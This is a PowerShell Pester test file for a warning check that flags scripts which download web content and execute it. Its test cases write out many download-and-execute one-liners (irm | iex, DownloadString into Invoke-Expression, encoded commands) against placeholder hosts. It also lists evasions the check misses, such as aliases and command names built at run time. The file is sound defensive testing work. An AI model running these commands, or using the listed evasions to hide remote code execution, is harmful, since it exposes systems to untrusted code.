# Tests for the advisory web request check in tools\Submit-SigningRequest.ps1.
#
# The check reads the parsed script, so these cases cover many spellings of the same call (case, line breaks,
# escaped names, aliases, .NET calls) and the harmless scripts that only mention the patterns in strings,
# comments or data. The check only warns and never refuses a file, so every case expects Pass (no warning) or
# Warn. It is a hint for the reviewer, not a security control, so the last test records what it does not follow.
#
# Written in the syntax subset that runs on Pester 3.4 and Pester 5: Describe/It, BeforeAll/AfterAll,
# throw-based checks (Assert-That). No certificate, store, Git call or network is involved; every case writes
# a file in a throwaway folder under $env:PILOT_TEST_TEMP (or the user temp folder) and removes it in AfterAll.
# Each test loops over its inputs and reports all that misbehave, so one run shows the full list.

Describe 'Web request check: spellings and harmless mentions' {

    BeforeAll {
        $submitPath = Join-Path (Split-Path -Parent $PSScriptRoot) 'tools\Submit-SigningRequest.ps1'
        $baseTemp = if ($env:PILOT_TEST_TEMP) { $env:PILOT_TEST_TEMP } else { [IO.Path]::GetTempPath() }
        $tmpRoot = Join-Path $baseTemp ('web-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
        $webScripts = Join-Path $tmpRoot 'scripts'
        [void][IO.Directory]::CreateDirectory($webScripts)
        $bt = [string][char]96

        function Assert-That {
            param([bool]$Condition, [string]$Message)
            if (-not $Condition) { throw $Message }
        }

        # Returns Pass (no warning), Warn, SyntaxError or Error: <message>.
        function Get-WebOutcome {
            param([string]$Text)
            $f = Join-Path $webScripts 'Probe.ps1'
            [IO.File]::WriteAllText($f, ($Text + "`r`n"), (New-Object System.Text.UTF8Encoding($false)))
            try {
                $r = @(& $submitPath -InPlace -InputFile $f -ScriptsRoot $webScripts -Owner 'T' -RequestId 'PR-1' -Purpose 'p' -WarningAction SilentlyContinue) | Select-Object -Last 1
                if (@($r.Warnings).Count -gt 0) { return 'Warn' }
                return 'Pass'
            }
            catch {
                if ($_.Exception.Message -like 'PowerShell syntax error*') { return 'SyntaxError' }
                return ('Error: ' + $_.Exception.Message)
            }
        }

        # Runs every case and returns the names of those whose outcome is not in the allowed list. A case marked
        # Syntax5 uses a form that only PowerShell 7 can read (for example a leading pipe); on Windows PowerShell
        # 5.1 the file stops at the syntax check instead, which is also correct.
        function Get-Misses {
            param([object[]]$Cases, [string[]]$Allowed)
            $miss = @()
            foreach ($c in $Cases) {
                $o = Get-WebOutcome $c.Text
                if ($o -eq 'SyntaxError' -and $c.ContainsKey('Syntax5') -and $PSVersionTable.PSVersion.Major -lt 7) { $o = $Allowed[0] }
                if ($Allowed -notcontains $o) { $miss += ("{0} (got {1})" -f $c.Name, $o) }
            }
            $miss
        }
    }

    AfterAll {
        if (Test-Path -LiteralPath $tmpRoot) { Remove-Item -LiteralPath $tmpRoot -Recurse -Force -ErrorAction SilentlyContinue }
    }

    It 'warns on case variants, tabs, and pipelines split over lines in the usual ways' {
        $cases = @(
            @{ Name = 'upper case'; Text = 'IWR https://x.test/a | IEX' },
            @{ Name = 'tab after pipe'; Text = "irm https://x.test/a |`tInvoke-Expression" },
            @{ Name = 'pipe at end of line'; Text = "irm https://x.test/a |`r`n  iex" },
            @{ Name = 'backtick then pipe line'; Text = ("irm https://x.test/a " + $bt + "`r`n  | iex") },
            @{ Name = 'trailing spaces after backtick'; Text = ("irm https://x.test/a " + $bt + "  `r`n  | iex"); Syntax5 = $true },
            @{ Name = 'pipe then comment then iex on the same joined line'; Text = "irm https://x.test/a | <# c #> iex" },
            @{ Name = 'hash inside a string is not a comment'; Text = "irm 'https://x.test/a#frag' | iex" },
            @{ Name = 'foreach block on one line'; Text = 'irm https://x.test/a | ForEach-Object { iex $_ }' },
            @{ Name = 'WebClient DownloadString into iex'; Text = "iex ((New-Object Net.WebClient).DownloadString('https://x.test/a'))" },
            @{ Name = 'script block built from web on one line'; Text = '[ScriptBlock]::Create( (irm https://x.test/a) )' }
        )
        $miss = @(Get-Misses $cases @('Warn'))
        Assert-That ($miss.Count -eq 0) ('no warning, or refused: ' + ($miss -join '; '))
    }

    It 'gives a warning or nothing, never a refusal, for comments, ordinary web calls and a download that is saved' {
        $cases = @(
            @{ Name = 'line comment'; Text = '# iwr x | iex' },
            @{ Name = 'block comment'; Text = '<# iex (irm x) #>' },
            @{ Name = 'plain irm'; Text = "irm https://api.corp.test/v1/items -Headers @{ A = 'b' }" },
            @{ Name = 'iwr with OutFile'; Text = "Invoke-WebRequest -Uri 'https://x.test/a.zip' -OutFile `$dest" },
            @{ Name = 'OutFile on a continued line'; Text = ("Invoke-WebRequest -Uri `$u " + $bt + "`r`n -OutFile `$p") },
            @{ Name = 'POST with JSON body'; Text = "Invoke-RestMethod -Method Post -Uri https://api.corp.test/x -Body (ConvertTo-Json @{ a = 1 }) -ContentType 'application/json'" },
            @{ Name = 'content piped to ConvertFrom-Json'; Text = '(iwr https://x.test/a.json).Content | ConvertFrom-Json' },
            @{ Name = 'curl.exe alone'; Text = 'curl.exe -s https://x.test/health' },
            @{ Name = 'variable named iexVal'; Text = '$iexVal = 1; Write-Output $iexVal' },
            @{ Name = 'Start-Process iexplore after irm'; Text = 'irm https://x.test/a | Out-Null; Start-Process iexplore.exe' },
            @{ Name = 'function named Get-Curl'; Text = "function Get-Curl { 1 }`r`nGet-Curl" }
        )
        $miss = @(Get-Misses $cases @('Pass', 'Warn'))
        Assert-That ($miss.Count -eq 0) ('refused or errored: ' + ($miss -join '; '))
    }

    It 'warns when the fetch and the run are on separate statements, because it reads the whole script' {
        $cases = @(
            @{ Name = 'variable then Invoke-Expression'; Text = "`$c = irm https://x.test/a`r`nInvoke-Expression `$c" },
            @{ Name = 'DownloadString then Invoke-Expression'; Text = "`$c = (New-Object Net.WebClient).DownloadString('https://x.test/a')`r`nInvoke-Expression `$c" },
            @{ Name = 'splat into Invoke-Expression'; Text = "`$p = @{ Command = (irm https://x.test/a) }`r`nInvoke-Expression @p" },
            @{ Name = 'Invoke-Expression on its own'; Text = "Invoke-Expression 'Get-Date'" }
        )
        $miss = @(Get-Misses $cases @('Warn'))
        Assert-That ($miss.Count -eq 0) ('expected exactly a warning: ' + ($miss -join '; '))
    }

    It 'gives no warning to harmless scripts that only mention the patterns inside strings, here-strings or data' {
        # A security team writes hunting and scanning scripts; these are exactly the files that name the patterns.
        $cases = @(
            @{ Name = 'Select-String pattern list'; Text = "Get-ChildItem *.ps1 | Select-String -Pattern 'Invoke-WebRequest|Invoke-Expression|iex'" },
            @{ Name = 'KQL in a string'; Text = "`$q = `"DeviceProcessEvents | where ProcessCommandLine has_any ('iex','Invoke-WebRequest')`"" },
            @{ Name = 'Write-Verbose message'; Text = "Write-Verbose 'Using Invoke-WebRequest, never Invoke-Expression'" },
            @{ Name = 'array of banned names'; Text = "`$banned = @('Invoke-Expression','Invoke-WebRequest','iex','iwr')" },
            @{ Name = 'here-string documentation'; Text = "`$d = @`"`r`nDo not run curl | iex`r`n`"@" },
            @{ Name = 'here-string single-quoted'; Text = "`$h = @'`r`niwr http://x | iex`r`n'@`r`nWrite-Output `$h" },
            @{ Name = 'log line naming a tool'; Text = "Write-Output 'Hunting WebClient and iex abuse in logs'" },
            @{ Name = 'double-quoted sentence'; Text = 'Write-Output "curl then iex is bad"' },
            @{ Name = 'hashtable key called iex'; Text = "`$h = @{ iex = 1 }; irm https://x.test/a | Out-Null" },
            @{ Name = 'fixture written to disk'; Text = "Set-Content t.ps1 'iwr x | iex'" }
        )
        $miss = @(Get-Misses $cases @('Pass'))
        Assert-That ($miss.Count -eq 0) ('warned or refused although harmless: ' + ($miss -join '; '))
    }

    It 'warns on a script block built from web content however the type name or the line breaks are written' {
        $cases = @(
            @{ Name = 'full type name'; Text = '[System.Management.Automation.ScriptBlock]::Create((irm https://x.test/a))' },
            @{ Name = 'break after Create('; Text = "[ScriptBlock]::Create(`r`n (irm https://x.test/a))" },
            @{ Name = 'fetch on the next line inside the parentheses'; Text = "`$s = [scriptblock]::Create(`r`n  (Invoke-RestMethod https://x.test/a)`r`n)" }
        )
        $miss = @(Get-Misses $cases @('Warn'))
        Assert-That ($miss.Count -eq 0) ('no warning: ' + ($miss -join '; '))
    }

    It 'warns on Invoke-Expression of web content when the call is split over lines or its name is escaped' {
        $cases = @(
            @{ Name = 'open parenthesis then fetch on next line'; Text = "iex (`r`n irm https://x.test/a`r`n)" },
            @{ Name = 'pipe, blank line, iex'; Text = "irm https://x.test/a |`r`n`r`n iex" },
            @{ Name = 'pipe, comment line, iex'; Text = "iwr https://x.test/a |`r`n # note`r`n iex" },
            @{ Name = 'pipeline continued with a leading pipe (PowerShell 7 syntax)'; Text = "irm https://x.test/a`r`n  | iex"; Syntax5 = $true },
            @{ Name = 'foreach block opened on the fetch line'; Text = "irm https://x.test/a |`r`n ForEach-Object {`r`n  iex `$_`r`n }" },
            @{ Name = 'backtick inside the command name'; Text = ('irm https://x.test/a | ie' + $bt + 'x') }
        )
        $miss = @(Get-Misses $cases @('Warn'))
        Assert-That ($miss.Count -eq 0) ('no warning: ' + ($miss -join '; '))
    }

    It 'warns on encoded commands and on a script block created from a variable' {
        $cases = @(
            @{ Name = 'powershell -EncodedCommand'; Text = 'powershell.exe -NoProfile -EncodedCommand SQBFAFgA' },
            @{ Name = 'pwsh -enc'; Text = 'pwsh -enc SQBFAFgA' },
            @{ Name = 'powershell -e'; Text = 'powershell -e SQBFAFgA' },
            @{ Name = 'ScriptBlock Create from a variable'; Text = "`$t = Get-Content .\x.txt -Raw`r`n`$s = [scriptblock]::Create(`$t)`r`n`$s.Invoke()" },
            @{ Name = 'InvokeCommand.InvokeScript'; Text = '$ExecutionContext.InvokeCommand.InvokeScript($t)' }
        )
        $miss = @(Get-Misses $cases @('Warn'))
        Assert-That ($miss.Count -eq 0) ('passed with no warning: ' + ($miss -join '; '))
    }

    It 'does not treat a host that only starts with localhost as a local host in the plain http warning' {
        $o = Get-WebOutcome "irm http://localhost.evil.test/a"
        Assert-That ($o -eq 'Warn') "http://localhost.evil.test was '$o', expected Warn"
    }

    It 'does not follow a command name that is built or looked up at run time (a limit of the hint, not a control)' {
        $cases = @(
            @{ Name = 'name built from strings'; Text = "irm https://x.test/a | & (`"i`" + `"ex`")" },
            @{ Name = 'alias set to Invoke-Expression'; Text = "Set-Alias run Invoke-Expression`r`nrun (irm https://x.test/a)" },
            @{ Name = 'Get-Command lookup'; Text = 'iwr https://x.test/a | & (Get-Command Invoke-Expression)' },
            @{ Name = 'Start-Process with an encoded command'; Text = "Start-Process powershell -ArgumentList '-enc','SQBFAFgA'" }
        )
        $miss = @(Get-Misses $cases @('Pass'))
        Assert-That ($miss.Count -eq 0) ('expected no warning for these documented misses: ' + ($miss -join '; '))
    }
}
